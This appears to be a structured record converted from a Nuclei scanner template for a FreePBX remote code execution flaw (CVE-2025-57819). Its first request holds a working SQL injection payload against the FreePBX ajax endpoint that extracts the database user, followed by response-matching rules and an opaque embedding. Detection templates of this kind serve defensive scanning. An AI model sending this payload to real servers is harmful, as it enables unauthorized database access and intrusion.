# Slot: 554efdfa33cc0a8c
## Domain
security/nuclei/critical

## Invariant
FreePBX - Remote Code Execution

## Context
tags: cve, cve2025, freepbx, sqli, rce, kev, intrusive, vkev, vuln
cwe: 
provenance: nuclei-templates/http/cves/2025/CVE-2025-57819.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/admin/ajax.php?module=FreePBX%5Cmodules%5Cendpoint%5Cajax&command=model&template=x&model=model&brand=x' AND EXTRACTVALUE(1,CONCAT('~USER:',(SELECT USER()),'~')) -- "]
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=[]

## Gate
- regex part=body values=['XPATH syntax error.*~.*~', 'utility.functions.php', '~USER:([^~]+)~'] cond=and
- dsl part=body values=["contains(body, 'Whoops') && status_code == 500"] cond=or
- dsl part=body values=["contains(x_poc, 'CVE-2025-57819')"] cond=or
- dsl part=body values=["contains(body, 'Whoops') && status_code == 500"] cond=or

## Embedding
7u/z+BjsABL5/wYDDPIL/gn+AfEFAvfr9Bf96/7LB+8P/wv8+vT5+wMM7RUG+Qf4GBUG9+8OGd4VB/EI/SPTFwgY/e3++/IGAhP+//D9++rr+QQB/AwAICUKCQUi+O4CGQUFf+z96PsY+gDw/wIWAxroDfID/AQH/gT/BhYICCb7Bx0GCv338hD/Euz0AATw8xL1Cf7v+xXqCQQFGAj5BgDn+zf/1voQB/30/f3q/fz0Hf4O8vgHDPj64wUQAeTs6RkL//fwDPEuBvcM5vL27f8B/RYCB8z99iIMDvAR9IwK9vXx7gXk9f4VCe/Q+/0S6gL6/+Xs8RoQNAEh7w0HFNMIAwEdCgbu+QzcGeP/+xwDBRMHGBT+/vzpDhz96O8d/Rz7Jen/NvzxD/fsCgUA+fMM9QAVBwUW7AT/9QMS9ZX7BPD1ChnH1PwDAfYDBA8q7QcC8wcyFwvy8hEWD/IDA/wDCP8F+fbvFP/+AfHn+AX7/Qn9+xkLHefoDwrxFQf3

## Metadata
- source: marked
- severity: critical
